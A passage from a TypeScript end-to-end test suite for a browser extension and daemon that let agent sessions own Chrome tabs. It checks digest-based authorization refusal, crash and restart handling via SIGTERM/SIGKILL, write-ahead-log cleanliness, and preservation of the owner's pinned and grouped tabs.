      // 3. Wrong recovery_digest fails closed on the real daemon without closing the live session.
      const wrongDigestSession = await stack.open(chrome, "bridge-wrong-digest");
      const wrongDigestTabs = await stack.ownedTabs(wrongDigestSession);
      const wrongDigest =
        wrongDigestSession.digest === "0".repeat(64) ? "1".repeat(64) : "0".repeat(64);
      const wrongBridge = createDaemonSessionBridge({
        controlSocketPath: daemonSocket,
        sessionId: wrongDigestSession.sessionId,
        recoveryDigest: wrongDigest,
      });
      try {
        let refusalMsg = "";
        try {
          await wrongBridge.handoff({
            reason: "Unauthorized attempt",
            timeoutMs: 10_000,
            notifyOwner: true,
          });
        } catch (err) {
          refusalMsg = err instanceof Error ? err.message : String(err);
        }
        expect(refusalMsg).toContain("unauthorized_caller");
        expect(refusalMsg).not.toContain(wrongDigest);
        expect(await stack.ownedTabs(wrongDigestSession)).toEqual(wrongDigestTabs);
      } finally {
        await stack.closeSession(chrome, wrongDigestSession).catch(() => undefined);
        if (wrongDigestTabs.length > 0) {
          await expectGone(wrongDigestTabs);
        }
      }
    } finally {
      if (preservedTabIds.length > 0) {
        await chrome
          .inExtension(`chrome.tabs.remove(${JSON.stringify(preservedTabIds)})`)
          .catch(() => undefined);
      }
    }
  }, 60_000);

  test(
    "ephemeral ungrouped tabs write 0 saved_tab_group WAL records across close, revoke, pin, keep_tabs, SIGTERM restore, and SIGKILL",
    async () => {
      const walProfile = await stack.addProfile("profile-ephemeral-wal");
      let restoredContext: BrowserContext | undefined;
      try {
        const walOwner = await walProfile.context.newPage();
        await walOwner.goto(`${fixtures.url}/owner`);

        // 1. Default session new -> navigate -> popup -> session close (closed_tabs >= 2, surviving_tabs: 0).
        {
          const session = await stack.open(walProfile, "wal-normal");
          const [firstTab = 0] = await stack.ownedTabs(session);
          expect(firstTab).toBeGreaterThan(0);
          expect(await walProfile.groups()).toEqual([]);

          const exec = await stack.connect(session);
          const agent = await exec.ensurePage();
          await agent.goto(`${fixtures.url}/popup-test`);
          await agent.locator("#open-delayed").click();
          const owned = await waitFor("ungrouped popup adopted", async () => {
            const ids = await stack.ownedTabs(session);
            return ids.length >= 2 ? ids : undefined;
          });
          expect(await walProfile.groups()).toEqual([]);
          await exec.close();

          const closed = await stack.closeSession(walProfile, session);
          expect(Number(closed.closed_tabs)).toBeGreaterThanOrEqual(2);
          expect(closed.surviving_tabs).toBe(0);
          await expectGone(owned, walProfile);
          assertZeroSavedTabGroupWal(walProfile.userDataDir, "normal_close_with_popup");
        }

        // 2. Revoke drains active ungrouped session with 0 saved_tab_group WAL records.
        {
          const session = await stack.open(walProfile, "wal-revoke");
          const exec = await stack.connect(session);
          await (await exec.ensurePage()).goto(`${fixtures.url}/app?revoke=1`);
          await exec.close();
          const owned = await stack.ownedTabs(session);
          expect(await walProfile.groups()).toEqual([]);

          const revoked = await stack.cli("revoke", ...stack.targetArgs(walProfile));
          expect(revoked.drained_sessions).toBe(1);
          await expectGone(owned, walProfile);
          assertZeroSavedTabGroupWal(walProfile.userDataDir, "revoke");
        }

        // 3. Owner pin preservation: pinned agent tab stays open & pinned while sibling tab closes cleanly.
        {
          const session = await stack.open(walProfile, "wal-pin");
          const exec = await stack.connect(session);
          const page1 = await exec.ensurePage();
          await page1.goto(`${fixtures.url}/app?pin=keep`);
          const page2 = await exec.context.newPage();
          await page2.goto(`${fixtures.url}/app?pin=close`);
          const owned = await waitFor("two ungrouped pin-test tabs", async () => {
            const ids = await stack.ownedTabs(session);
            return ids.length === 2 ? ids : undefined;
          });
          await exec.close();

          const tabsBeforePin = await walProfile.tabs();
          const pinnedTabId =
            tabsBeforePin.find(
              ({ id, url }) => owned.includes(id) && url === `${fixtures.url}/app?pin=keep`,
            )?.id ?? 0;
          const closedTabId = owned.find((id) => id !== pinnedTabId) ?? 0;
          expect(pinnedTabId).toBeGreaterThan(0);
          expect(closedTabId).toBeGreaterThan(0);

          await walProfile.inExtension(`chrome.tabs.update(${pinnedTabId}, { pinned: true })`);
          await waitFor("pinned tab released from ownership", async () => {
            const ids = await stack.ownedTabs(session);
            return !ids.includes(pinnedTabId) ? true : undefined;
          });

          const closed = await stack.closeSession(walProfile, session);
          expect(closed.closed_tabs).toBe(1);
          expect(closed.surviving_tabs).toBe(0);
          await expectGone([closedTabId], walProfile);

          const pinnedLive = (await walProfile.inExtension(
            `chrome.tabs.get(${pinnedTabId}).then(({ id, pinned, groupId, url }) => ({ id, pinned, groupId, url }))`,
          )) as { id: number; pinned: boolean; groupId: number; url: string };
          expect(pinnedLive).toEqual({
            id: pinnedTabId,
            pinned: true,
            groupId: NO_GROUP,
            url: `${fixtures.url}/app?pin=keep`,
          });
          expect(await walProfile.groups()).toEqual([]);
          assertZeroSavedTabGroupWal(walProfile.userDataDir, "owner_pin_preservation");
          await walProfile.inExtension(`chrome.tabs.remove([${pinnedTabId}])`);
        }

        // 5. Explicit keep_tabs: true handoff preserves ungrouped tab untouched with 0 WAL records.
        {
          const session = await stack.open(walProfile, "wal-keep-tabs");
          const exec = await stack.connect(session);
          await (await exec.ensurePage()).goto(`${fixtures.url}/app?handoff=keep`);
          await exec.close();
          const [keptTabId = 0] = await stack.ownedTabs(session);
          expect(keptTabId).toBeGreaterThan(0);

          const keepReport = await stack.cli(
            "session",
            "close",
            session.sessionId,
            "--digest",
            session.digest,
            "--keep-tabs",
            ...stack.targetArgs(walProfile),
          );
          expect(keepReport).toMatchObject({
            type: "session_closed",
            session_id: session.sessionId,
            closed_tabs: 0,
            surviving_tabs: 0,
          });
          expect(Number(keepReport.preserved_tabs)).toBeGreaterThanOrEqual(1);
          expect((await walProfile.tabs()).find(({ id }) => id === keptTabId)).toEqual({
            id: keptTabId,
            groupId: NO_GROUP,
            url: `${fixtures.url}/app?handoff=keep`,
          });
          expect(await walProfile.groups()).toEqual([]);
          assertZeroSavedTabGroupWal(walProfile.userDataDir, "keep_tabs_handoff");
          await walProfile.inExtension(`chrome.tabs.remove([${keptTabId}])`);
        }

        // 6. Browser SIGTERM exit + --restore-last-session restart while an ungrouped session is open:
        //    0 saved_tab_group records, 0 owner_review_groups, and post-restart tab is never blindly closed!
        {
          const sigtermSession = await stack.open(walProfile, "wal-sigterm");
          const exec = await stack.connect(sigtermSession);
          await (await exec.ensurePage()).goto(`${fixtures.url}/app?before-sigterm=1`);
          await exec.close();
          // Give Chrome's SessionService a moment to flush the active tab before SIGTERM.
          await Bun.sleep(2_500);

          const rootPid = findChromeRootPid(walProfile.userDataDir);
          expect(rootPid).toBeGreaterThan(0);
          process.kill(rootPid ?? 0, "SIGTERM");
          await waitFor(
            "Chrome SIGTERM exit",
            () =>
              !isPidAlive(rootPid ?? 0) &&
              !existsSync(join(walProfile.userDataDir, "SingletonLock"))
                ? true
                : undefined,
            30_000,
          );
          assertZeroSavedTabGroupWal(walProfile.userDataDir, "after_sigterm");

          restoredContext = await relaunchRestoredContext(
            stack,
            walProfile.userDataDir,
            walProfile.extensionId,
          );
          await stack.waitReady(walProfile);
          const restoredWorker = await waitFor("restored worker", () =>
            restoredContext
              ?.serviceWorkers()
              .find((candidate) => candidate.url().includes(walProfile.extensionId)),
          );
          const restoredTabs = (await restoredWorker.evaluate(
            "chrome.tabs.query({}).then((all) => all.map(({ id, groupId, url }) => ({ id, groupId, url })))",
          )) as { id: number; groupId: number; url: string }[];
          const restoredGroups = (await restoredWorker.evaluate(
            "chrome.tabGroups.query({}).then((all) => all.map(({ id, title, color }) => ({ id, title, color })))",
          )) as { id: number; title: string; color: string }[];

          expect(restoredGroups).toEqual([]);
          expect((await stack.status(walProfile)).owner_review_groups).toBe(0);
          const restoredAgentTab = restoredTabs.find(
            ({ url }) => url === `${fixtures.url}/app?before-sigterm=1`,
          );
          expect(restoredAgentTab).toBeDefined();
          expect(restoredAgentTab?.groupId).toBe(NO_GROUP);

          // Even calling revoke after restart MUST NEVER blindly close the pre-restart restored tab!
          await stack.cli("revoke", ...stack.targetArgs(walProfile));
          const tabsAfterRevoke = (await restoredWorker.evaluate(
            "chrome.tabs.query({}).then((all) => all.map(({ id, groupId, url }) => ({ id, groupId, url })))",
          )) as { id: number; groupId: number; url: string }[];
          expect(tabsAfterRevoke.some(({ id }) => id === restoredAgentTab?.id)).toBe(true);
          assertZeroSavedTabGroupWal(walProfile.userDataDir, "after_sigterm_restore");
        }
      } finally {
        await restoredContext?.close().catch(() => undefined);
        await walProfile.close().catch(() => undefined);
      }

      // 7. Browser SIGKILL crash while an ungrouped session + popup are open -> 0 saved_tab_group records!
      const sigkillProfile = await stack.addProfile("profile-ephemeral-sigkill");
      try {
        const session = await stack.open(sigkillProfile, "wal-sigkill");
        const exec = await stack.connect(session);
        const agent = await exec.ensurePage();
        await agent.goto(`${fixtures.url}/popup-test`);
        await agent.locator("#open-delayed").click();
        await waitFor("sigkill popup adopted", async () => {
          const ids = await stack.ownedTabs(session);
          return ids.length >= 2 ? ids : undefined;
        });
        expect(await sigkillProfile.groups()).toEqual([]);
        await exec.close();
        await Bun.sleep(1_000);

        const rootPid = findChromeRootPid(sigkillProfile.userDataDir);
        expect(rootPid).toBeGreaterThan(0);
        process.kill(rootPid ?? 0, "SIGKILL");
        await waitFor("Chrome SIGKILL exit", () => (isPidAlive(rootPid ?? 0) ? undefined : true));
        assertZeroSavedTabGroupWal(sigkillProfile.userDataDir, "after_sigkill");
      } finally {
        await sigkillProfile.close().catch(() => undefined);
      }
    },
    LAUNCH_TIMEOUT_MS * 2 + 120_000,
  );

  test("preserves owner-grouped tabs on move-to-personal-group and supports explicit opt-in useTabGroups via popup toggle", async () => {
    // 4. Owner move-into-personal-group preservation: tab moved into owner group stays open in owner group.
    const cleanupOwnerIds: number[] = [];
    try {
      const session = await stack.open(chrome, "move-to-group");
      const exec = await stack.connect(session);
      const page1 = await exec.ensurePage();
      await page1.goto(`${fixtures.url}/app?move=keep`);
      const page2 = await exec.context.newPage();
      await page2.goto(`${fixtures.url}/app?move=close`);
      const owned = await waitFor("two ungrouped move-test tabs", async () => {
        const ids = await stack.ownedTabs(session);
        return ids.length === 2 ? ids : undefined;
      });
      await exec.close();

      const tabsBefore = await chrome.tabs();
      const movedTabId =
        tabsBefore.find(
          ({ id, url }) => owned.includes(id) && url === `${fixtures.url}/app?move=keep`,
        )?.id ?? 0;
      const siblingTabId = owned.find((id) => id !== movedTabId) ?? 0;
      expect(movedTabId).toBeGreaterThan(0);
      expect(siblingTabId).toBeGreaterThan(0);

      const ownerAnchor = (await chrome.inExtension(
        `chrome.tabs.create({ url: ${JSON.stringify(`${fixtures.url}/app?owner-group-anchor=1`)}, active: false }).then((t) => t.id)`,
      )) as number;
      cleanupOwnerIds.push(ownerAnchor, movedTabId);
      const personalGroupId = (await chrome.inExtension(
        `chrome.tabs.group({ tabIds: [${ownerAnchor}, ${movedTabId}] }).then(async (gid) => { await chrome.tabGroups.update(gid, { title: "Personal Work", color: "green" }); return gid; })`,
      )) as number;

      await waitFor("moved tab released from session ownership", async () => {
        const ids = await stack.ownedTabs(session);
        return !ids.includes(movedTabId) ? true : undefined;
      });

      const closed = await stack.closeSession(chrome, session);
      expect(closed.closed_tabs).toBe(1);
      expect(closed.surviving_tabs).toBe(0);
      await waitFor("sibling tab removed", async () => {
        const live = new Set((await chrome.tabs()).map(({ id }) => id));
        return live.has(siblingTabId) ? undefined : true;
      });

      const liveTabs = await chrome.tabs();
      expect(liveTabs.find(({ id }) => id === movedTabId)).toEqual({
        id: movedTabId,
        groupId: personalGroupId,
        url: `${fixtures.url}/app?move=keep`,
      });
      const liveGroups = await chrome.groups();
      expect(
        liveGroups.some(({ id, title }) => id === personalGroupId && title === "Personal Work"),
      ).toBe(true);
    } finally {
      const safeCleanupIds = cleanupOwnerIds.filter((id) => Number.isSafeInteger(id) && id > 0);
      if (safeCleanupIds.length > 0) {
        const idsLiteral = safeCleanupIds.map((id) => `${Math.trunc(id)}`).join(", ");
        await chrome
          .inExtension(
            `chrome.tabs.ungroup([${idsLiteral}]).catch(() => undefined).then(() => chrome.tabs.remove([${idsLiteral}]))`,
          )
          .catch(() => undefined);
      }
    }

    // Explicit opt-in useTabGroups: true via popup #use-tab-groups toggle still groups & ungroups cleanly.
    await chrome.withPopup(async (popup) => {
      const toggle = popup.locator("#use-tab-groups");
      const caveat = popup.locator("#use-tab-groups-caveat");
      expect(await toggle.isChecked()).toBe(false);
      expect((await caveat.innerText()).trim().length).toBeGreaterThan(20);
      await toggle.check();
      await waitFor("useTabGroups toggle checked", async () =>
        (await toggle.isChecked()) ? true : undefined,
      );
    });

    try {
      await chrome.inExtension(`(() => {
        globalThis.optInClosing = [];
        chrome.tabs.onUpdated.addListener((id, change) => {
          if (change.groupId === -1) optInClosing.push("ungrouped " + id);
        });
        chrome.tabs.onRemoved.addListener((id) => optInClosing.push("removed " + id));
      })()`);
      const groupedSession = await stack.open(chrome, "optin-grouped");
      const [groupedTabId = 0] = await stack.ownedTabs(groupedSession);
      const groups = await chrome.groups();
      expect(groups).toHaveLength(1);
      expect(groups[0]?.title).toStartWith("optin-grouped · ");
      expect(groups[0]?.color).toBe("blue");
      expect((await chrome.tabs()).find(({ id }) => id === groupedTabId)?.groupId).toBe(
        groups[0]?.id ?? 0,
      );

      expect(await stack.closeSession(chrome, groupedSession)).toEqual({
        type: "session_closed",
        session_id: groupedSession.sessionId,
        closed_tabs: 1,
        surviving_tabs: 0,
        preserved_tabs: 0,
      });
      await expectGone([groupedTabId]);
      const events = (await chrome.inExtension("optInClosing")) as string[];
      const ungroupedIdx = events.indexOf(`ungrouped ${groupedTabId}`);
      expect(ungroupedIdx).toBeGreaterThanOrEqual(0);
      expect(events.indexOf(`removed ${groupedTabId}`)).toBeGreaterThan(ungroupedIdx);
    } finally {
      await chrome.withPopup(async (popup) => {
        const toggle = popup.locator("#use-tab-groups");
        if (await toggle.isChecked()) {
          await toggle.uncheck();
          await waitFor("useTabGroups toggle unchecked", async () =>
            (await toggle.isChecked()) ? undefined : true,
          );
        }
      });
    }

    // Switching back off immediately returns new sessions to ungrouped ephemeral mode.
    const backUngrouped = await stack.open(chrome, "back-ungrouped");
    const backTabs = await stack.ownedTabs(backUngrouped);
    expect(await chrome.groups()).toEqual([]);
    expect((await stack.closeSession(chrome, backUngrouped)).surviving_tabs).toBe(0);
    await expectGone(backTabs);
  }, 90_000);

  // Runs last: enables opt-in useTabGroups to leave an unverified restored owner_review group
  // behind, then switches back to default ungrouped mode and verifies daemon SIGKILL orphan
  // reconciliation closes ONLY verified orphans while preserving personal and owner_review tab IDs.
  test("leaves a group without creation-time proof to the owner and preserves it across SIGKILL orphan reconciliation", async () => {
    await chrome.withPopup(async (popup) => {
      const toggle = popup.locator("#use-tab-groups");
      await toggle.check();
      await waitFor("useTabGroups toggle checked for owner_review test", async () =>
        (await toggle.isChecked()) ? true : undefined,
      );
    });
    const unproven = await stack.open(chrome, "unproven");
    const reviewTabIds = await stack.ownedTabs(unproven);
    expect(reviewTabIds.length).toBeGreaterThan(0);
    await chrome.withPopup(async (popup) => {
      const toggle = popup.locator("#use-tab-groups");
      await toggle.uncheck();
      await waitFor("useTabGroups toggle unchecked for orphan test", async () =>
        (await toggle.isChecked()) ? undefined : true,
      );
    });
    // Reloading clears `storage.session`, as a browser restart does.
    await chrome.inExtension("void setTimeout(() => chrome.runtime.reload(), 100)");
    await waitFor(
      "owner review",
      async () => ((await stack.status(chrome)).owner_review_groups === 1 ? true : undefined),
      45_000,
    );
    await stack.waitReady(chrome);
    const groupsBeforeSigkill = await chrome.groups();
    expect(groupsBeforeSigkill).toHaveLength(1);
    const reviewGroupId = groupsBeforeSigkill[0]?.id ?? -1;
    for (const id of reviewTabIds) {
      expect((await chrome.tabs()).some((tab) => tab.id === id)).toBe(true);
    }

    // Open a fresh verified session alongside the owner_review group and a personal shared tab.
    const personalPage = await chrome.context.newPage();
    try {
      await personalPage.goto(`${fixtures.url}/app`);
      const personalTabId =
        (await chrome.tabs()).find(({ url }) => url === `${fixtures.url}/app`)?.id ?? 0;
      expect(personalTabId).toBeGreaterThan(0);

      const orphan = await stack.open(chrome, "orphan-beside-review");
      const orphanTabIds = await stack.ownedTabs(orphan);
      expect(orphanTabIds.length).toBeGreaterThan(0);
      await chrome.withPopup(async (popup) => {
        await chrome.inExtension(`chrome.tabs.update(${personalTabId}, { active: true })`);
        const shared = (await popup.evaluate(
          `chrome.runtime.sendMessage({ type: "popup.share", value: ${JSON.stringify(orphan.sessionId)} })`,
        )) as { state?: { tabShared?: boolean }; error?: string };
        expect(shared.error).toBeUndefined();
        expect(shared.state?.tabShared).toBe(true);
      });

      // Kill daemon abruptly, restart fresh daemon, and wait for extension hello/hello_ack.
      await stack.stopDaemon("SIGKILL");
      await stack.startDaemon();
      const reconcileStart = performance.now();
      await stack.waitReady(chrome);
      await waitFor("orphan tab IDs reconciled on reconnect", async () => {
        const live = new Set((await chrome.tabs()).map(({ id }) => id));
        return orphanTabIds.some((id) => live.has(id)) ? undefined : true;
      });
      recordLatency("daemon_sigkill_reconcile_with_owner_review", reconcileStart);

      // Exact orphan tab IDs are gone, while exact personal & owner_review tab IDs and the review group remain.
      const liveTabs = await chrome.tabs();
      const liveIds = new Set(liveTabs.map(({ id }) => id));
      for (const id of orphanTabIds) {
        expect(liveIds.has(id)).toBe(false);
      }
      for (const id of reviewTabIds) {
        expect(liveIds.has(id)).toBe(true);
      }
      expect(liveIds.has(personalTabId)).toBe(true);
      expect(liveIds.has(ownerTab)).toBe(true);
      const remainingGroups = await chrome.groups();
      expect(remainingGroups).toHaveLength(1);
      expect(remainingGroups[0]?.id).toBe(reviewGroupId);
      expect(cleanupLatencies.length).toBeGreaterThanOrEqual(5);
    } finally {
      await personalPage.close().catch(() => undefined);
    }
  }, 120_000);
});
